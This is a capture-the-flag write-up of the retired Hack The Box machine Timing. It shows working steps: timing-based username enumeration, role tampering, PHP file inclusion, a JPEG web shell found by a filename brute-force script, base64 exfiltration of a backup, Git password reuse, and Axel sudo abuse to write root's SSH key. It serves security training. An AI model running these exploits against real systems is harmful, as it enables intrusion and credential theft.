---
title: "Hack The Box — Timing"
summary: "Timing chains a login timing leak, role tampering, PHP file inclusion and avatar upload into RCE, then Git password reuse and Axel sudo abuse into root."
platform: "Hack The Box"
contentType: "machine"
publicationPolicy: "retired"
difficulty: "Medium"
os: "Linux"
solvedAt: 2026-12-05
publishedAt: 2026-12-05
tags:
  - timing-attack
  - user-enumeration
  - broken-access-control
  - local-file-inclusion
  - file-upload
  - remote-code-execution
  - git-history
  - password-reuse
  - sudo
  - privilege-escalation
tools:
  - Nmap
  - curl
  - Burp Suite
  - Python
  - Git
  - Axel
  - SSH
cves: []
htbUrl: "https://app.hackthebox.com/machines/Timing"
cover: "/images/writeups/hackthebox/machines/timing/timing.png"
coverAlt: "Hack The Box Timing machine artwork showing a purple figure inside an orange clock-like ring"
featured: false
draft: false
---

> This write-up documents an authorized Hack The Box lab. [Hack The Box marks Timing as "Writeups Available"](https://app.hackthebox.com/machines/Timing) and explains on that profile that machine write-ups unlock once content is retired. This follows [HTB's publication rule for retired content](https://help.hackthebox.com/en/articles/12325897-hack-the-box-platform-rules). Flag values, session cookies, VPN addresses, and private SSH keys are omitted. The old password below is a credential from this retired lab and is included only to reproduce the attack path.

## Executive summary

Timing exposes a PHP login on port 80. The login takes about one second longer when a username exists, revealing `aaron`; his web password is also `aaron`. A profile update accepts a `role` parameter absent from the form, granting access to the avatar uploader. The `image.php` endpoint includes a user-selected file, so a PHP filter reveals source code and a JPG containing PHP can be executed. The upload filename appears random but hashes the literal string `$file_hash` with the server time, making it predictable. Code execution as `www-data` exposes a web backup with Git history; an old database password is reused for Aaron's SSH account. Finally, a sudo-allowed downloader honors Aaron's `.axelrc` and writes our public key to root's SSH authorization file.

## Target information

| Item | Value |
| --- | --- |
| Target | Timing |
| Platform | Hack The Box |
| Difficulty | Medium |
| Operating system | Linux |
| Publication policy | Retired; [HTB machine profile and write-ups](https://app.hackthebox.com/machines/Timing) |
| Solved | 5 December 2026 |
| Main weaknesses | Login timing leak, mass assignment of `role`, local file inclusion, predictable upload name, password reuse, sudo downloader configuration |

Start a retired Timing instance and connect Kali to the HTB VPN. Use the IP assigned to your own instance. In every new Kali shell, set `TARGET` again:

```bash
TARGET="YOUR_TARGET_IP"
```

## Enumeration

### Scan and inspect the web service

A full TCP scan with service detection found SSH and Apache:

```bash
nmap "$TARGET" -T5 -sVC -p-
```

```text
22/tcp open  ssh   OpenSSH 7.6p1 Ubuntu 4ubuntu0.5
80/tcp open  http  Apache httpd 2.4.29 (Ubuntu)
```

Nmap reported a retransmission-cap warning at `-T5`. If a port scan looks incomplete, repeat it at a slower timing. Visiting `http://$TARGET/` redirects to `/login.php`, the main attack surface.

### Enumerate the username through response time

Submit the same invalid password for a nonexistent user and a candidate username. The login request uses POST parameters `user` and `password`, with `login` in the query string:

```bash
for user in randomuser123 aaron; do
  for attempt in 1 2 3; do
    curl -s -o /dev/null -w "$user: %{time_total}s\n" \
      -d "user=$user&password=WrongPass123" \
      "http://$TARGET/login.php?login=1"
  done
done
```

In my run, `randomuser123` took about **0.12 s** and `aaron` about **1.20 s** across three attempts. Repeat the test to distinguish a consistent one-second difference from network jitter. A username list can be tested the same way, keeping request rates low enough for timing comparisons to remain meaningful.

The later source review explains the signal: `login.php` calls a one-second sleep when a username exists, before it verifies the password. The timing result establishes **only the username**. Trying the common password-reuse guess `aaron:aaron` then succeeds in the web login; the timing attack does not recover the password.

## Initial access

### Set the omitted profile role

After signing in as `aaron`, the home page shows user ID 2 and an **Edit profile** link. Submit the profile form while intercepting the request in Burp Suite. Its body contains four visible fields:

```text
POST /profile_update.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

firstName=...&lastName=...&email=...&company=...
```

Keep the existing field values and append `&role=1` to the body, then forward the request:

```text
firstName=...&lastName=...&email=...&company=...&role=1
```

Refresh the page. The **Admin panel** link appears and `/avatar_uploader.php` becomes accessible. The user ID displayed by the home page is distinct from the `role` value. The server accepted a privilege field supplied by the client even though the form never presented it.

### Confirm file inclusion and read the uploader

The page source and its JavaScript lead to the image endpoint. Its `img` parameter normally selects an image, for example:

```bash
curl -sG --data-urlencode 'img=images/background.jpg' \
  "http://$TARGET/image.php" -o background.jpg
file background.jpg
```

A PHP filter turns the selected PHP file into Base64 before it is included. This lets us read the source instead of executing it:

```bash
curl -sG \
  --data-urlencode 'img=php://filter/convert.base64-encode/resource=upload.php' \
  "http://$TARGET/image.php" | base64 -d | sed -n '1,45p'
```

The endpoint is **`image.php`**, singular. The relevant lines of `upload.php` are:

```php
$upload_dir = "images/uploads/";
$file_hash = uniqid();
$file_name = md5('$file_hash' . time()) . '_' . basename($_FILES["fileToUpload"]["name"]);
$target_file = $upload_dir . $file_name;
$imageFileType = strtolower(pathinfo($target_file, PATHINFO_EXTENSION));
```

The upload handler permits the `.jpg` extension and checks image data with `getimagesize()` when the form includes `submit`. A normal JPEG with PHP appended passes the image test. Because `'$file_hash'` is in **single quotes**, PHP hashes the literal characters `$file_hash` rather than the result of `uniqid()`. Only the server's Unix time in seconds must be estimated.

### Upload a JPEG containing PHP

Create a one-pixel JPEG and append a minimal command handler. The JPEG remains recognizable as an image:

```bash
convert -size 1x1 xc:white avatar.jpg
printf '\n<?php if (isset($_GET["cmd"])) system($_GET["cmd"]); ?>\n' >> avatar.jpg
file avatar.jpg
```

Use the Admin panel to upload `avatar.jpg`. Capture the upload request and response in **Burp Suite → Proxy → HTTP history**. Confirm that the response says `The file has been uploaded.` and copy its `Date` response header. The Date is in GMT, so it can be converted directly to a Unix timestamp. Keep the original filename exactly as `avatar.jpg` for the next step.

Run the following from the Kali directory containing the file. Set `TARGET` as above and replace `PASTE_UPLOAD_RESPONSE_DATE` with the **Date value from the upload response** (for example, `Sat, 05 Dec 2026 13:59:29 GMT`):

```bash
UPLOAD_DATE='PASTE_UPLOAD_RESPONSE_DATE'
export TARGET UPLOAD_DATE
python3 - <<'PY'
import hashlib
import os
from email.utils import parsedate_to_datetime
from pathlib import Path
from urllib.error import HTTPError
from urllib.parse import urlencode
from urllib.request import urlopen

target = os.environ["TARGET"]
date_header = os.environ["UPLOAD_DATE"]
timestamp = int(parsedate_to_datetime(date_header).timestamp())
endpoint = f"http://{target}/image.php"

for offset in range(-30, 31):
    value = f"$file_hash{timestamp + offset}"
    digest = hashlib.md5(value.encode()).hexdigest()
    path = f"images/uploads/{digest}_avatar.jpg"
    url = endpoint + "?" + urlencode({"img": path, "cmd": "id"})
    try:
        with urlopen(url, timeout=5) as response:
            body = response.read()
    except HTTPError as error:
        body = error.read()
    if b"uid=" in body:
        print("FOUND:", path)
        print(body[body.index(b"uid="):].decode(errors="replace").splitlines()[0])
        Path("upload_path.txt").write_text(path)
        break
else:
    print("No match within 30 seconds of the upload response. Recheck Date and filename.")
PY
```

The successful request includes the uploaded JPEG through `image.php`; PHP executes the appended code when the file is included. The output should identify `www-data`, for example `uid=33(www-data)`. Directly visiting a `.jpg` URL would serve image bytes; the include is the step that interprets the PHP.

### Retrieve the source backup

From `www-data`, list `/opt` through the same include. `strings` makes the text output readable despite the JPEG bytes at the start of the response:

```bash
UPLOAD_PATH=$(cat upload_path.txt)
curl -sG --data-urlencode "img=$UPLOAD_PATH" \
  --data-urlencode 'cmd=ls -lah /opt' \
  "http://$TARGET/image.php" | strings
```

This reveals `/opt/source-files-backup.zip`. The following uses the saved upload path, marks the command output so the JPEG bytes can be ignored, and downloads the ZIP to Kali:

```bash
export TARGET
python3 - <<'PY'
import base64
import os
import zipfile
from pathlib import Path
from urllib.parse import urlencode
from urllib.request import urlopen

target = os.environ["TARGET"]
path = Path("upload_path.txt").read_text().strip()
cmd = "printf __START__; /usr/bin/base64 -w0 /opt/source-files-backup.zip; printf __END__"
url = f"http://{target}/image.php?" + urlencode({"img": path, "cmd": cmd})
body = urlopen(url, timeout=30).read()
start = body.find(b"__START__")
end = body.find(b"__END__", start)
if start < 0 or end < 0:
    raise SystemExit("Backup transfer failed; inspect the command response.")
archive_bytes = base64.b64decode(body[start + len(b"__START__"):end], validate=True)
Path("source-files-backup.zip").write_bytes(archive_bytes)
with zipfile.ZipFile("source-files-backup.zip") as archive:
    print("Downloaded", len(archive_bytes), "bytes")
    print("Git repository present:", any(name.startswith("backup/.git/") for name in archive.namelist()))
PY
```

The ZIP contains a `backup/` tree and a `.git` directory. Extract it locally and review the change history of the database connection file:

```bash
unzip -q source-files-backup.zip -d extracted
git -C extracted/backup log --oneline --all
git -C extracted/backup log -p --all -- db_conn.php
```

The `db_conn updated` commit changes the application's database password. The **old** value in the removed (`-`) line is:

```text
S3cr3t_unGu3ss4bl3_p422w0Rd
```

That value is a retired lab credential. It also works as the SSH password for `aaron`:

```bash
ssh aaron@"$TARGET"
id
ls -l ~/user.txt
```

Read or submit the user flag in your own instance; its value is intentionally omitted here.

## Privilege escalation

### Inspect the permitted root program

As Aaron, inspect sudo rights and the delegated script:

```bash
sudo -l
cat /usr/bin/netutils
```

`sudo -l` allows `/usr/bin/netutils` as root without a password. The script runs `java -jar /root/netutils.jar`. Choosing its HTTP mode invokes Axel to download a URL. Axel reads `~/.axelrc`, where `default_filename` specifies the output filename for a URL without a final filename. The trust boundary fails because Aaron controls this configuration while the download runs with root privileges.

### Write a public key to root's SSH authorization file

In a **new Kali terminal**, keep the private key outside the web server's directory and serve only the public key. Replace `tun0` if your HTB VPN uses a different interface:

```bash
LHOST=$(ip -4 -o addr show tun0 | awk '{print $4}' | cut -d/ -f1)
ssh-keygen -t ed25519 -N '' -f timing_root_key
mkdir -p keyserve
cp timing_root_key.pub keyserve/index.html
sudo python3 -m http.server 80 --bind "$LHOST" --directory keyserve
```

Keep that server running. In Aaron's SSH session, create the per-user Axel configuration and launch the sudo-allowed program:

```bash
printf 'default_filename = /root/.ssh/authorized_keys\n' > ~/.axelrc
sudo /usr/bin/netutils
```

Choose `[1] HTTP` and supply `http://YOUR_VPN_IP/` with the trailing slash. This requests a directory index, so Axel uses `default_filename`. The important output is:

```text
Opening output file /root/.ssh/authorized_keys
Downloaded ... byte in ... seconds
```

If Axel instead chooses `authorized_keys.0`, a file with the original name already exists and this exact path will not grant access. In this run it wrote `authorized_keys` and root accepted the key. Back on Kali, from the directory containing the private key:

```bash
ssh -i timing_root_key root@"$TARGET"
id
ls -l /root/root.txt
```

The final `id` shows `uid=0(root)`. Read or submit the root flag in your own instance; do not publish its value.

## What did not work

- My first Bash loop for uploaded-filename candidates did not run because that Kali shell's `PATH` omitted `/usr/bin` and `/bin`. The failure came from the attacker environment, not the target. Running the Python version via `/usr/bin/python3` bypassed it.

## Attack path

1. Scan SSH and Apache, then use the login's consistent one-second response difference to identify `aaron`.
2. Log in with the weak lab password and submit the omitted `role=1` field through the profile update.
3. Read `upload.php` through `image.php` and a PHP Base64 filter; upload a valid JPG with appended PHP.
4. Reconstruct the time-based upload name and include the JPG to execute `id` as `www-data`.
5. Recover the ZIP in `/opt`, inspect its Git history, and reuse the removed database password for Aaron's SSH account.
6. Use Aaron's `.axelrc` to direct a root-run Axel download into `/root/.ssh/authorized_keys`, then authenticate as root.

## Lessons learned

- Timing differences are authentication output. Equal error messages do not prevent username enumeration when the code takes different paths.
- Sensitive fields must be authorized on the server. Hiding `role` in a form does not stop a client from submitting it.
- An image extension and image-data check do not make a file safe to execute through a PHP include. Source disclosure made the upload naming bug obvious.
- Git history and backup archives can preserve retired credentials. The password reuse turned an application secret into a Linux login.
- A sudo program must not inherit user-controlled download configuration when it writes files as root. Restrict its output path and environment.

## References

- [Hack The Box platform rules for retired content](https://help.hackthebox.com/en/articles/12325897-hack-the-box-platform-rules)
- [Hack The Box Timing machine profile and official write-up](https://app.hackthebox.com/machines/Timing)
- [PHP conversion filters](https://www.php.net/manual/en/filters.convert.php)
- [Axel example configuration](https://github.com/axel-download-accelerator/axel/blob/master/doc/axelrc.example)
- [Git log documentation](https://git-scm.com/docs/git-log)
